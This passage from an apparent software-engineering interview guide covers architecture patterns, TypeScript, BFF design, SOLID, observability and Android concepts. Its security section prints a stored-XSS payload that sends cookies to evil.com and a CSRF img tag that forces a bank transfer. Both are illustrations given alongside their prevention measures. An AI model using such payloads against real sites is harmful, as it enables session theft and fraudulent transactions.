    FRAMEWORK -->|"depends on"| ADAPTER -->|"depends on"| USECASE -->|"depends on"| ENTITY

    RULE["Dependency Rule:\nSource code can only point inward\nENTITY has ZERO imports from outer layers\nCan swap React for Vue without touching Use Cases"]

    style ENTITY fill:#22c55e,color:#fff
    style USECASE fill:#0078D4,color:#fff
    style ADAPTER fill:#8b5cf6,color:#fff
    style FRAMEWORK fill:#f59e0b,color:#fff
    style RULE fill:#ef4444,color:#fff
```

**In practice:** A `PlaceOrderUseCase` class imports only `OrderRepository` interface (defined in the same inner ring). The actual `SQLiteOrderRepository` implementation (outer ring) depends on that interface — not vice versa. You can swap SQLite for PostgreSQL without touching `PlaceOrderUseCase`.

---

**Q14: What is the Facade pattern and how is it used in frontend?**

**Answer:**
Facade provides a simplified interface to a complex subsystem. The caller doesn't need to know about all the moving parts inside.

**Frontend example:**
```typescript
// WITHOUT FACADE: caller must know internals
const response = await fetch('/api/users', {
  method: 'GET',
  headers: { 'Authorization': `Bearer ${getToken()}`, 'Content-Type': 'application/json' },
  signal: AbortSignal.timeout(5000)
})
if (!response.ok) { /* retry logic ... */ }
const data = await response.json()

// WITH FACADE: simple interface hiding complexity
const data = await apiClient.get<User[]>('/users')
// apiClient.get() internally handles: auth headers, retry, timeout, error handling, JSON parsing
```

The `apiClient` Facade hides `fetch`, token refresh, retry logic, error normalization — callers just call `.get()` / `.post()`.

---

## 4. TypeScript Advanced Q&A

**Q15: What is the difference between `unknown` and `any` in TypeScript?**

| | `any` | `unknown` |
|---|---|---|
| **Assignment** | Assignable to/from anything | Can receive any value, but can't be assigned without narrowing |
| **Operations** | No type checking — you can call any method | Must narrow type before use |
| **Safety** | Opt out of type system — unsafe | Safe — forces you to check the type first |
| **When to use** | Legacy JS migration, truly dynamic values (escape hatch) | API responses, user input — you get *something* but must handle all types |

```typescript
// any — unsafe, no errors (type checking disabled)
let x: any = "hello"
x.toFixed(2) // TypeScript is fine with this — runtime error!

// unknown — safe, must narrow before use
let y: unknown = "hello"
if (typeof y === "string") {
  y.toUpperCase() // OK — narrowed to string
}
y.toUpperCase() // Error: Object is of type 'unknown'
```

---

**Q16: What are TypeScript Generics and why are they useful?**

**Answer:**
Generics allow writing type-safe code that works with multiple types without losing type information.

```typescript
// Without generics — loses type info
function getFirst(arr: any[]): any {
  return arr[0]
}
const name = getFirst(["Alice", "Bob"]) // name is 'any' — no autocomplete, no safety

// With generics — type flows through
function getFirst<T>(arr: T[]): T {
  return arr[0]
}
const name = getFirst(["Alice", "Bob"]) // name is 'string' — type inference works!
const num = getFirst([1, 2, 3])         // num is 'number'

// Real-world: typed API response
async function fetchData<T>(url: string): Promise<T> {
  const response = await fetch(url)
  return response.json() as T
}
const users = await fetchData<User[]>('/api/users') // users is User[]
```

---

**Q17: What are TypeScript Decorators and where are they used?**

**Answer:**
Decorators are a stage-3 TC39 proposal (stable in TypeScript 5+) and experimental feature for adding metadata or transforming classes, methods, properties, or parameters.

```typescript
// Class decorator — adds logging to all method calls
function WithLogging(constructor: Function) {
  console.log(`Class ${constructor.name} instantiated`)
}

@WithLogging
class UserService {
  getUser(id: string) { /* ... */ }
}

// Method decorator — measures execution time
function Trace(target: any, key: string, descriptor: PropertyDescriptor) {
  const original = descriptor.value
  descriptor.value = async function(...args: any[]) {
    const start = Date.now()
    const result = await original.apply(this, args)
    console.log(`${key} took ${Date.now() - start}ms`)
    return result
  }
}
```

**Common usage:** NestJS (`@Controller`, `@Get`, `@Injectable`), Angular (`@Component`, `@Input`), TypeORM (`@Entity`, `@Column`), class-validator (`@IsEmail`, `@MinLength`).

---

**Q18: What is the difference between `interface` and `type` for defining function signatures?**

```typescript
// Both can define function types
interface Formatter {
  (value: string): string
}

type Formatter = (value: string) => string

// IMPORTANT DIFFERENCE: interface can be extended/merged
interface Animal {
  name: string
}
interface Animal {  // Declaration merging — adds to same interface
  age: number
}
// Animal now has both name and age

// type cannot be redeclared
type Animal = { name: string }
type Animal = { age: number } // Error: Duplicate identifier 'Animal'
```

**Rule of thumb:** Use `interface` for object shapes that may be extended (especially in library code). Use `type` for unions, intersections, computed types, and function types.

---

**Q19: What are TypeScript `keyof` and `typeof` operators?**

```typescript
// keyof — produces a union of all keys of a type
interface User {
  id: number
  name: string
  email: string
}
type UserKeys = keyof User // "id" | "name" | "email"

function getProperty<T, K extends keyof T>(obj: T, key: K): T[K] {
  return obj[key]
}
getProperty(user, "name")  // TypeScript knows return type is string
getProperty(user, "age")   // Error: "age" is not a key of User

// typeof — gets the type of a value (inferred from runtime value)
const defaultConfig = { theme: "dark", lang: "en", fontSize: 14 }
type Config = typeof defaultConfig
// Config is: { theme: string; lang: string; fontSize: number }
```

---

## 5. BFF Pattern Deep-Dive

```mermaid
flowchart TD
    subgraph PROBLEM ["Problem: One API for All Clients"]
        GENERIC_API["Generic Backend API\n- Returns ALL fields (over-fetch for mobile)\n- Cannot handle different auth schemes\n- Aggregation logic pushed to each frontend client\n- Mobile and web get same payload shape"]
    end

    subgraph SOLUTION ["Solution: Backend for Frontend"]
        WEB_CLIENT2["Web Client\n(React, Next.js)"] --> WEB_BFF2["Web BFF\n(Node.js / Next.js API Routes)\n- Aggregates: user + orders + recommendations\n- Returns rich payload optimized for large screen\n- Server-side session handling\n- Can render server components"]

        MOB_CLIENT2["Mobile Client\n(iOS / Android)"] --> MOB_BFF2["Mobile BFF\n(.NET Minimal API / Express)\n- Lightweight: only essential fields\n- JWT-based auth optimized for native apps\n- Push notification token registration\n- Handles poor connectivity edge cases"]

        WEB_BFF2 --> BACKEND["Downstream Microservices\n(User Service, Order Service,\nProduct Service, Recommendation Engine)"]
        MOB_BFF2 --> BACKEND
    end

    style GENERIC_API fill:#ef4444,color:#fff
    style WEB_BFF2 fill:#0078D4,color:#fff
    style MOB_BFF2 fill:#22c55e,color:#fff
    style BACKEND fill:#0f172a,color:#fff
```

**Q20: What are the main responsibilities of a BFF?**

| Responsibility | Example |
|---|---|
| **Request aggregation** | Merge `/users/{id}` + `/orders?userId={id}` + `/recommendations/{userId}` into one response |
| **Response transformation** | Convert ISO date strings to user's local timezone; format prices to locale currency |
| **Authentication** | Handle OAuth token exchange; manage session cookies; inject auth headers to downstream calls |
| **Protocol translation** | Accept REST from client → call gRPC downstream services |
| **Client-specific optimization** | Mobile BFF compresses images; web BFF includes additional metadata for SEO |
| **Error handling** | Translate downstream errors to client-friendly messages; implement retry for downstream |
| **Rate limiting** | Protect downstream services from frontend load spikes |

---

## 6. RADIO Framework Worked Example

### Design: "Twitter/X-like News Feed"

```mermaid
flowchart LR
    R["R — Requirements\nFunctional:\n• View personalized feed (posts from followed users)\n• Infinite scroll\n• Like/Retweet/Comment\n• Real-time new post notifications\n\nNon-Functional:\n• < 2s initial load\n• 100M DAU\n• 99.9% availability\n• Offline: show last 50 cached posts"] --> A

    A["A — Architecture\n• Next.js SSG for initial shell\n• Client-side infinite scroll\n• WebSocket connection for real-time updates\n• BFF aggregates user service + post service + media service\n• CDN for images + static assets\n• Redis for feed cache"] --> D

    D["D — Data Model & API\nPost: { id, authorId, content, mediaUrls[], likes, createdAt }\nGET /feed?cursor=<timestamp>&limit=20 (cursor pagination)\nWS /realtime — push new post notifications\nPOST /posts/{id}/like — optimistic UI"] --> I

    I["I — Interface & Optimizations\n• IntersectionObserver for infinite scroll trigger\n• React Query with stale-while-revalidate for feed cache\n• Images: lazy-loaded, srcset for DPR, WebP format\n• Service Worker caches last 50 posts offline\n• Debounce search input 300ms\n• Critical CSS inline, rest async"] --> O

    O["O — Observability\n• Sentry for JS errors + performance\n• LCP target < 2.5s, CLS < 0.1\n• Feature flag: disable WebSockets fallback to SSE\n• A/B test: chronological vs algorithmic feed\n• Synthetic monitoring on key user journeys"]

    style R fill:#0078D4,color:#fff
    style A fill:#8b5cf6,color:#fff
    style D fill:#22c55e,color:#fff
    style I fill:#f59e0b,color:#fff
    style O fill:#ef4444,color:#fff
```

---

## 7. SOLID Principles Q&A

**Q21: Give a real frontend/mobile example of violating and fixing the Single Responsibility Principle.**

**Violation:**
```typescript
// GOD COMPONENT — does everything
const ProductPage = () => {
  const [products, setProducts] = useState([])
  const [loading, setLoading] = useState(false)
  const [user, setUser] = useState(null)

  useEffect(() => {
    fetch('/api/products').then(r => r.json()).then(setProducts)  // fetching
    fetch('/api/user').then(r => r.json()).then(setUser)           // fetching
  }, [])

  const formatPrice = (p) => `$${(p / 100).toFixed(2)}`           // formatting
  const validateAuth = () => user?.role === 'admin'                // auth logic
  const trackView = () => analytics.track('product_view')         // analytics

  return ( /* rendering */ )
}
```

**Fix:**
```typescript
// Separate responsibilities
const useProducts = () => { /* fetching only */ }
const useAuth = () => { /* auth only */ }
const formatPrice = (cents: number) => `$${(cents / 100).toFixed(2)}` // utility
const ProductCard = ({ product }) => { /* rendering only */ }
const ProductPage = () => { /* orchestrates, renders */ }
```

---

**Q22: What does the Open/Closed Principle look like in a TypeScript UI pattern?**

**Violation:** Adding a new chart type requires modifying existing code:
```typescript
function renderChart(type: string, data: any[]) {
  if (type === 'bar') { renderBarChart(data) }
  else if (type === 'line') { renderLineChart(data) }
  else if (type === 'pie') { /* add more if/else to ADD a new type */ }
}
```

**Fix:** Open for extension (add new type), closed for modification:
```typescript
interface Chart {
  render(data: any[]): JSX.Element
}

class BarChart implements Chart {
  render(data: any[]) { return <BarChartComponent data={data} /> }
}
class LineChart implements Chart {
  render(data: any[]) { return <LineChartComponent data={data} /> }
}
// To add PieChart: new class PieChart implements Chart — no existing code changes
class ChartFactory {
  static create(type: string): Chart { /* map type to class */ }
}
```

---

**Q23: Explain the Dependency Inversion Principle in an iOS/Android context.**

```mermaid
flowchart LR
    subgraph WRONG ["Wrong — Tight Coupling"]
        VC["ViewController / Activity"] -->|"Directly imports and creates"| COREDATA["CoreData / Room\n(Specific implementation)"]
    end

    subgraph RIGHT ["Right — Dependency Inversion"]
        VC2["ViewController / Activity"] -->|"Depends on abstraction"| REPO["FeedRepository\n(Protocol / Interface)"]
        REPO -->|"Concrete implementation injected"| CD_IMPL["CoreDataFeedRepository"]
        REPO -->|"Test implementation injected"| MOCK_REPO["MockFeedRepository\n(returns test data in-memory)"]
    end

    style COREDATA fill:#ef4444,color:#fff
    style REPO fill:#22c55e,color:#fff
    style MOCK_REPO fill:#0078D4,color:#fff
```

High-level modules (ViewController, ViewModel) define what they need via abstractions (protocols/interfaces). Low-level modules (CoreData, Room, network layer) implement those abstractions. The DI container wires them together at runtime.

---

## 8. Design Patterns Q&A

**Q24: What is the Observer pattern and how is it used in modern frameworks?**

**Answer:**
Observer defines a one-to-many relationship: when the Subject (Observable) state changes, all registered Observers are notified automatically.

```mermaid
flowchart LR
    SUBJECT["Subject / Observable\n(holds state)\n+ subscribe(Observer)\n+ unsubscribe(Observer)\n+ notify() — calls all observers"] -->|"Notifies on change"| O1["Observer 1\n(UI Component A)"]
    SUBJECT -->|"Notifies on change"| O2["Observer 2\n(UI Component B)"]
    SUBJECT -->|"Notifies on change"| O3["Observer 3\n(Analytics Tracker)"]

    style SUBJECT fill:#0f172a,color:#fff
    style O1 fill:#22c55e,color:#fff
    style O2 fill:#22c55e,color:#fff
    style O3 fill:#8b5cf6,color:#fff
```

**Framework implementations:**
- React: `useState` (Zustand store) + component re-renders on state change
- SwiftUI: `@ObservableObject` + `@Published` properties
- Android: `LiveData.observe(lifecycleOwner, observer)`
- RxJS: `Observable.subscribe(observer)`
- DOM: `addEventListener('click', handler)`

---

**Q25: What is the Strategy pattern and when should you use it on the frontend?**

**Answer:**
Strategy defines a family of algorithms, encapsulates each one, and makes them interchangeable. The client selects the strategy at runtime.

```typescript
// Strategy interface
interface SortStrategy<T> {
  sort(items: T[]): T[]
}

// Concrete strategies
class PriceAscending implements SortStrategy<Product> {
  sort(items: Product[]) { return [...items].sort((a, b) => a.price - b.price) }
}
class RatingDescending implements SortStrategy<Product> {
  sort(items: Product[]) { return [...items].sort((a, b) => b.rating - a.rating) }
}
class Newest implements SortStrategy<Product> {
  sort(items: Product[]) { return [...items].sort((a, b) => b.createdAt - a.createdAt) }
}

// Context: user selects sort strategy
const productList = new ProductList(new PriceAscending()) // inject at runtime
productList.setStrategy(new RatingDescending()) // swap strategy without changing ProductList
```

---

**Q26: What is the Singleton pattern, when is it useful, and when is it an anti-pattern?**

**Answer:**

| | Appropriate Singleton | Anti-pattern Singleton |
|---|---|---|
| **Example** | Logger, Analytics, EventBus | NetworkManager, DataRepository |
| **Why OK** | True single instance needed (one logger per app) | Creates hidden global state — hard to test |
| **Why problematic for the bad example** | NetworkManager as singleton makes unit testing impossible (can't inject mock) | — |
| **Solution for anti-pattern** | Use DI container — inject `NetworkService` protocol, not a concrete singleton | — |

---

## 9. Observability & Monitoring

### Monitoring Stack

```mermaid
flowchart TD
    SOURCES2["Data Sources"] --> LOGS["Application Logs\n(Winston, Pino, console.log\nStructured: JSON format\nLogLevel: debug/info/warn/error)"]
    SOURCES2 --> METRICS["Metrics\n(Prometheus, StatsD, Datadog agent)\nCounters, Gauges, Histograms\nRequest rate, error rate, latency p95/p99"]
    SOURCES2 --> TRACES["Distributed Traces\n(OpenTelemetry, Jaeger, Zipkin)\nEnd-to-end request tracing\nIdentify slow dependencies"]

    LOGS --> AGGREGATOR["Log Aggregator\n(ELK / Datadog / Splunk / Grafana Loki)"]
    METRICS --> DASHBOARD["Dashboards\n(Grafana, Datadog, CloudWatch)"]
    TRACES --> TRACE_UI["Trace Explorer\n(Jaeger, Zipkin, Datadog APM)"]

    DASHBOARD --> ALERT["Alerting\nPagerDuty / OpsGenie\nAlert on: error rate spike,\nlatency > SLO, crash rate increase"]

    style LOGS fill:#0078D4,color:#fff
    style METRICS fill:#22c55e,color:#fff
    style TRACES fill:#8b5cf6,color:#fff
    style ALERT fill:#ef4444,color:#fff
```

**Q27: What is the difference between logging, metrics, and traces?**

| | Logs | Metrics | Traces |
|---|---|---|---|
| **What** | Timestamped events with context | Numeric measurements over time | End-to-end path of a single request |
| **Format** | Text / JSON records | Number + labels (Prometheus format) | Spans with parent/child relationships |
| **Best for** | Debugging specific errors; audit trails | Alerting; dashboards; SLOs | Performance bottleneck identification; dependency mapping |
| **Cardinality** | High (every event) | Low-Medium (label combos) | High (one trace per request) |
| **Storage cost** | High | Low | Medium |

---

**Q28: What is an SLO (Service Level Objective)?**

**Answer:**
An SLO is a target measurement for a service's reliability:
- **SLA** (Service Level Agreement) — contractual commitment to customers
- **SLO** (Service Level Objective) — internal target that's stricter than SLA
- **SLI** (Service Level Indicator) — the actual measured metric

Example:
- SLA: 99.9% uptime (8.7 hours downtime/year permitted — if breached, refund customers)
- SLO: 99.95% uptime (target to stay well within SLA)
- SLI: `successful_requests / total_requests` measured over 30 days

**Error Budget:** Time (or request percentage) you can afford to be below SLO before breaching SLA. If SLO = 99.95%, error budget = 0.05% = ~26 minutes/month. Burn through the error budget = no more risky deployments until next month.

---

## 10. Security Q&A

**Q29: What is XSS (Cross-Site Scripting) and how do you prevent it?**

```mermaid
flowchart LR
    ATTACK["Attacker\nInjects: <script>document.location='evil.com?c='+document.cookie</script>\nin a comment, review, or form field"] -->|"Stored in DB"| SERVER["Server\nStores unsanitized content\nServes it to other users in HTML"]
    SERVER --> VICTIM["Victim's Browser\nExecutes injected script\nCookies/session stolen"]

    PREVENT["Prevention:\n1. React/Angular auto-escapes JSX output\n2. Never use innerHTML or dangerouslySetInnerHTML with user input\n3. DOMPurify.sanitize() for rich text\n4. Content-Security-Policy header restricts script sources\n5. HttpOnly cookies (can't be read by JS even if XSS occurs)"]

    style ATTACK fill:#ef4444,color:#fff
    style VICTIM fill:#ef4444,color:#fff
    style PREVENT fill:#22c55e,color:#fff
```

---

**Q30: What is CSRF (Cross-Site Request Forgery) and how is it prevented?**

**Answer:**
CSRF tricks a logged-in user's browser into making an unintended request to your server (because the browser automatically sends cookies).

**Example attack:**
1. User is logged into bank.com (session cookie is active)
2. User visits evil.com — malicious page has `<img src="https://bank.com/transfer?amount=10000&to=hacker">` 
3. Browser fetches that URL with the user's bank.com cookies — transfer executed!

**Prevention:**
- **`SameSite=Strict` or `SameSite=Lax` cookies** — browser won't send cookies on cross-site requests
- **CSRF Token** — hidden form field with a random token; server validates it matches the session token
- **Double Submit Cookie** — JS reads a non-HttpOnly cookie and submits it as a header; cross-site JS can't read cookies

**Modern standard:** `SameSite=Lax` cookies (default in modern browsers) + CSRF token for sensitive mutations (bank transfers, password change).


---

<a id="document-006"></a>
## Source: `Description-Questions2-Complete.md`

> Source content follows verbatim. The archived source is the canonical copy.

# Description Questions 2 — Complete Interview Guide (.NET)

---

## Table of Contents

1. [Android Development Concepts](#1-android-development-concepts)
2. [Frontend Architecture Patterns](#2-frontend-architecture-patterns)
3. [API Communication Patterns](#3-api-communication-patterns)
4. [UI Concepts & Performance](#4-ui-concepts--performance)
5. [Security for Frontend](#5-security-for-frontend)
6. [HLD Fundamentals](#6-hld-fundamentals)
7. [Database Concepts](#7-database-concepts)
8. [Caching](#8-caching)
9. [Load Balancers & Rate Limiting](#9-load-balancers--rate-limiting)
10. [Networking](#10-networking)
11. [Microservices vs Monolith](#11-microservices-vs-monolith)
12. [Message Queues](#12-message-queues)
13. [Retry Policies & API Evolution](#13-retry-policies--api-evolution)
14. [Testing](#14-testing)
15. [General Concepts](#15-general-concepts)
16. [Cross-Cutting Themes](#16-cross-cutting-themes)

---

## 1. Android Development Concepts

### Overview
Android is a Linux-based mobile OS. Its component model (Activity, Service, BroadcastReceiver, ContentProvider) and threading rules (main thread for UI only) are central interview topics. Mastering lifecycle, IPC (AIDL), and memory management separates senior candidates.

### Memory Leaks — Android, iOS, and UI Applications

**Root causes:** holding references to Context/Activity after it is destroyed, static fields, uncancelled callbacks, Handler messages, inner classes.

```mermaid
flowchart TD
    A["Activity / Fragment"] -->|"inner class holds ref"| B["Handler / AsyncTask"]
    B -->|"outlives Activity"| C["Memory Leak"]
    A -->|"static field"| D["Static Cache"]
    D -->|"GC cannot collect"| C
    A -->|"unregistered"| E["BroadcastReceiver / Listener"]
    E --> C

    classDef bad fill:#ef4444,color:#fff
    classDef warn fill:#f59e0b,color:#fff
    classDef good fill:#22c55e,color:#fff
    class C bad
    class B,D,E warn
    class A good
```

**Fixes:**
- Use `WeakReference<Context>` for background workers.
- Call `unregisterReceiver()` in `onStop/onDestroy`.
- Prefer `ViewModelScope` / `lifecycleScope` (auto-cancelled coroutines).
- Use LeakCanary for detection.

### BroadcastReceiver

A component that responds to system-wide or app broadcast intents. Can be static (manifest) or dynamic (registered in code).

```mermaid
sequenceDiagram
    participant System
    participant App
    participant Receiver as BroadcastReceiver
    System->>App: sendBroadcast(Intent)
    App->>Receiver: onReceive(context, intent)
    Note over Receiver: Must complete in < 10s
    Receiver-->>App: done
```

| Question | Answer |
|---|---|
| Static vs dynamic receiver? | Static = manifest, always active; Dynamic = registered in code, lifecycle-bound |
| Can a receiver start a long task? | No — `onReceive` runs on main thread, max ~10s; use `goAsync()` or start a Service |
| Ordered vs normal broadcast? | Ordered: receivers get it in priority order, can abort; Normal: delivered to all simultaneously |
| Security concern? | Use `LocalBroadcastManager` or permission restrictions to prevent external apps from sending |
| Difference from Service? | Receiver is event-driven and short-lived; Service runs in background for longer operations |

### Service vs IntentService

| Aspect | Service | IntentService |
|---|---|---|
| Thread | Main thread (must manage own) | Dedicated worker thread |
| Queue | No built-in queue | Queues intents sequentially |
| Lifecycle | Runs until stopped | Stops itself after last intent |
| Use case | Music player, ongoing tasks | One-shot background work |

### AIDL (Android Interface Definition Language)

AIDL enables IPC between processes. It generates a `Binder` stub/proxy pair allowing a client app to call methods in a remote service as if they were local.

```mermaid
flowchart LR
    Client["Client App"] -->|"bindService"| Proxy["AIDL Proxy"]
    Proxy -->|"Binder IPC"| Stub["AIDL Stub"]
    Stub --> Service["Remote Service"]

    classDef api fill:#0f172a,color:#fff
    classDef proc fill:#8b5cf6,color:#fff
    class Proxy,Stub api
    class Client,Service proc
```

### Fragment vs Activity

| Aspect | Activity | Fragment |
|---|---|---|
| Lifecycle | Independent | Tied to host Activity |
| Reuse | Not reusable | Reusable across Activities |
| Back stack | Activity back stack | Fragment manager back stack |
| Communication | Intents | ViewModel / interface callbacks |

### Looper, Handler, MessageQueue

Android's threading model: each thread can have a `Looper` that runs a `MessageQueue`. The main thread has one by default.

```mermaid
flowchart TD
    T["Worker Thread"] -->|"post(Runnable)"| H["Handler"]
    H --> MQ["MessageQueue"]
    MQ --> L["Looper.loop()"]
    L -->|"dispatch"| H2["Handler.handleMessage()"]
    H2 --> UI["UI Update on Main Thread"]

    classDef proc fill:#8b5cf6,color:#fff
    classDef store fill:#1e40af,color:#fff
    classDef good fill:#22c55e,color:#fff
    class H,H2 proc
    class MQ,L store
    class UI good
```

### Android NDK (Native Development Kit)

Allows writing performance-critical code in C/C++ and calling it from Java/Kotlin via JNI. Used for game engines, signal processing, and crypto.

### SQLite in Android

Lightweight relational DB bundled with Android. Accessed via `SQLiteOpenHelper`. Modern approach uses **Room** (an ORM abstraction over SQLite).

### Serializable vs Parcelable

| Aspect | Serializable | Parcelable |
|---|---|---|
| Implementation | Java reflection (automatic) | Manual `writeToParcel` |
| Performance | Slower (reflection overhead) | 10x faster |
| Use case | Simple/legacy | Passing objects between Activities |

### View vs ViewGroup

- **View**: Leaf UI element (Button, TextView, ImageView).
- **ViewGroup**: Container that holds other Views (LinearLayout, ConstraintLayout).

### ViewModel vs LiveData

- **ViewModel**: Survives configuration changes (rotation). Holds UI state.
- **LiveData**: Observable data holder. Notifies active observers (lifecycle-aware). No memory leak risk.

---

## 2. Frontend Architecture Patterns

### Overview
Frontend architecture defines how UI code is organized for testability, scalability, and maintainability. Patterns range from the foundational MVC to mobile-specific VIPER and modern feature-based Vertical Slices.

```mermaid
flowchart TD
    MVC["MVC\n(Foundation)"] --> MVP["MVP\n(Passive View)"]
    MVP --> MVVM["MVVM\n(Data Binding)"]
    MVVM --> HMVC["HMVC\n(Hierarchical)"]
    MVVM --> MVVMC["MVVMC\n(+ Coordinator)"]
    MVVMC --> VIPER["VIPER\n(Mobile)"]
    MVC --> Clean["Clean Architecture"]
    Clean --> Hex["Hexagonal\n(Ports & Adapters)"]
    Clean --> Scream["Screaming\nArchitecture"]
    Clean --> VS["Vertical Slices"]

    classDef found fill:#1e40af,color:#fff
    classDef adv fill:#8b5cf6,color:#fff
    classDef modern fill:#22c55e,color:#fff
    class MVC,MVP,MVVM found
    class HMVC,MVVMC,VIPER adv
    class Clean,Hex,Scream,VS modern
```

### MVC (Model-View-Controller)

Separates data (Model), UI (View), and coordination (Controller). Problem: "fat controller" as logic accumulates.

```
Web MVC Mapping:
  Model      → Redux / Vuex / Pinia (data store)
  View       → React / Vue Components (UI)
  Controller → Hooks / Composables
```

### MVP (Model-View-Presenter)

Presenter handles all logic; View is a passive interface. Improves testability because Presenter has no Android/DOM dependencies.

### MVVM (Model-View-ViewModel)

ViewModel exposes observable state; View binds to it. Two-way data binding reduces boilerplate.

```mermaid
flowchart LR
    V["View\n(UI Components)"] <-->|"data binding"| VM["ViewModel\n(UI state + commands)"]
    VM <-->|"repository pattern"| M["Model\n(Data / Domain)"]

    classDef ui fill:#22c55e,color:#fff
    classDef vm fill:#8b5cf6,color:#fff
    classDef data fill:#1e40af,color:#fff
    class V ui
    class VM vm
    class M data
```

### HMVC (Hierarchical MVC)

Breaks large apps into self-contained MVC units that can call each other. Each feature module has its own Model/View/Controller.

### MVVMC (+ Coordinator)

Adds a Coordinator layer to MVVM to manage navigation and screen transitions, keeping ViewModel navigation-free.

### VIPER

**V**iew · **I**nteractor · **P**resenter · **E**ntity · **R**outer — each has a single responsibility. Primarily iOS/mobile.

| Component | Responsibility |
|---|---|
| View | Display only, delegates to Presenter |
| Interactor | Business logic, data fetching |
| Presenter | Formats data for View |
| Entity | Plain data models |
| Router | Navigation between screens |

### Clean Architecture

Concentric layers with dependencies pointing inward. Core business logic knows nothing about frameworks or databases.

```mermaid
flowchart TD
    UI["UI / Controllers\n(Outer)"] --> UC["Use Cases\n(Application)"]
    UC --> Domain["Entities / Domain\n(Core)"]
    UI -->|"depends on"| UC
    UC -->|"depends on"| Domain
    DB["DB / External\n(Outer)"] -->|"implements interface"| Domain

    classDef outer fill:#f59e0b,color:#fff
    classDef app fill:#8b5cf6,color:#fff
    classDef core fill:#1e40af,color:#fff
    class UI,DB outer
    class UC app
    class Domain core
```

### Hexagonal Architecture (Ports & Adapters)

Core domain defines Ports (interfaces). Adapters implement them (REST, DB, Kafka). Makes the core fully testable without infrastructure.

### Screaming Architecture

Folder structure screams business domain, not technical layers. `/Orders/`, `/Payments/` not `/Controllers/`, `/Repositories/`.

### Vertical Slices

Each feature is a self-contained slice: own handler, query, command, UI. No shared layers that couple unrelated features.

| Question | Answer |
|---|---|
| MVC vs MVP key difference? | MVP: View is a passive interface; Presenter tested without UI framework |
| When to use VIPER? | Complex mobile apps needing strict separation; overkill for small screens |
| Clean Architecture's Dependency Rule? | Source code dependencies only point inward; outer layers depend on inner |
| Vertical Slices vs Clean Architecture? | Slices organize by feature; Clean by layers — they can be combined |
| Fat Controller problem? | Too much logic in Controller; fix by moving to Service/Use Case layer |

---

## 3. API Communication Patterns

### Overview
Modern apps use a mix of REST, GraphQL, gRPC, WebSockets, and SSE depending on communication style (request/response vs streaming), payload efficiency, and tooling.

```mermaid
flowchart LR
    Client["Client"] -->|"CRUD, simple"| REST["REST\n(HTTP/JSON)"]
    Client -->|"flexible queries"| GQL["GraphQL\n(HTTP/JSON)"]
    Client -->|"high perf, binary"| gRPC["gRPC\n(HTTP/2 + Protobuf)"]
    Client -->|"bidirectional realtime"| WS["WebSocket\n(TCP)"]
    Client -->|"server push"| SSE["SSE\n(HTTP/1.1)"]

    classDef api fill:#0f172a,color:#fff
    class REST,GQL,gRPC,WS,SSE api
```

### REST vs GraphQL vs gRPC

| Aspect | REST | GraphQL | gRPC |
|---|---|---|---|
| Protocol | HTTP/1.1+ | HTTP/1.1+ | HTTP/2 |
| Payload | JSON | JSON | Protobuf (binary) |
| Fetching | Fixed endpoints | Query exactly what you need | Defined in `.proto` |
| Over/Under-fetch | Yes | No | No |
| Streaming | No (polling) | Subscriptions | Bidirectional streaming |
| Use case | Public APIs | Complex UIs (news feed) | Internal microservices |

```mermaid
sequenceDiagram
    participant C as Client
    participant R as REST API
    participant G as GraphQL API
    C->>R: GET /users/1/posts (returns all fields)
    R-->>C: {id, title, body, author, comments, ...}
    Note over C: Over-fetched — needed only title
    C->>G: query { user(id:1) { posts { title } } }
    G-->>C: {posts: [{title: "..."}]}
    Note over C: Exact data returned
```

### HTTP/1.1 vs HTTP/2

| Feature | HTTP/1.1 | HTTP/2 |
|---|---|---|
| Multiplexing | No (one request per connection) | Yes (multiple streams) |
| Header compression | No | HPACK compression |
| Server push | No | Yes |
| Binary framing | No (text) | Yes |
| Head-of-line blocking | Yes | Solved at HTTP layer |

### WebSockets vs Webhooks

| Aspect | WebSocket | Webhook |
|---|---|---|
| Direction | Bidirectional | Server → Client (push) |
| Connection | Persistent TCP | One HTTP POST per event |
| Use case | Chat, live games | GitHub events, payment callbacks |
| Client initiated? | Yes | No (server pushes) |

### Server-Sent Events (SSE)

One-way server-to-client streaming over HTTP. Simpler than WebSockets for push-only use cases (live scores, notifications).

```csharp
// ASP.NET Core SSE endpoint
app.MapGet("/events", async (HttpContext ctx, CancellationToken ct) =>
{
    ctx.Response.Headers["Content-Type"] = "text/event-stream";
    ctx.Response.Headers["Cache-Control"] = "no-cache";

    while (!ct.IsCancellationRequested)
    {
        await ctx.Response.WriteAsync($"data: {DateTime.UtcNow}\n\n", ct);
        await ctx.Response.Body.FlushAsync(ct);
        await Task.Delay(1000, ct);
    }
});
```

### Polling vs Long-Polling

| Technique | How | Trade-off |
|---|---|---|
| Polling | Client asks every N seconds | Simple; wastes bandwidth |
| Long-Polling | Server holds request until data available | Fewer requests; complex server |
| SSE | Server streams events | Efficient; one-directional only |
| WebSocket | Full-duplex persistent | Best for chat; stateful |

| Question | Answer |
|---|---|
| When GraphQL over REST? | Multiple resource types on one screen; mobile bandwidth-sensitive apps |
| gRPC vs REST for microservices? | gRPC: typed contracts, binary efficiency, streaming; REST: human-readable, broad tooling |
| SSE vs WebSocket? | SSE for server-push only; WebSocket for bidirectional communication |
| HTTP/2 multiplexing benefit? | Eliminates head-of-line blocking; reduces latency on multiple parallel requests |
| WebSocket connection limit? | Stateful; harder to load-balance; use sticky sessions or pub/sub broker |

---

## 4. UI Concepts & Performance

### Overview
Modern UI engineering demands efficient data loading (pagination, infinite scroll), responsiveness (debouncing, throttling), and scalable code organization (MFE, module federation, BFF).

### Infinite Scroll vs Pagination

```mermaid
flowchart TD
    User["User scrolls / clicks"] --> Type{Pagination Type?}
    Type -->|"Offset"| OB["SELECT ... LIMIT 20 OFFSET 200\nSimple but slow on large offsets"]
    Type -->|"Cursor / Keyset"| KB["SELECT ... WHERE id > last_id LIMIT 20\nFast, consistent"]
    Type -->|"Infinite Scroll"| IS["Auto-fetch next page\non scroll threshold"]

    classDef warn fill:#f59e0b,color:#fff
    classDef good fill:#22c55e,color:#fff
    class OB warn
    class KB,IS good
```

**Offset-based:** Simple SQL `LIMIT/OFFSET`. Problem: slow on deep pages (DB must scan skipped rows) and inconsistent if rows are inserted/deleted.

**Cursor/Keyset-based:** Uses a stable column (e.g. `id` or `created_at`) as cursor. Consistent and O(log n) with an index.

### Debouncing vs Throttling

| Concept | Behaviour | Use Case |
|---|---|---|
| **Debouncing** | Fire after N ms of inactivity | Search-as-you-type autocomplete |
| **Throttling** | Fire at most once every N ms | Window resize, scroll events |

```csharp
// Debounce in .NET (RxNET / System.Reactive)
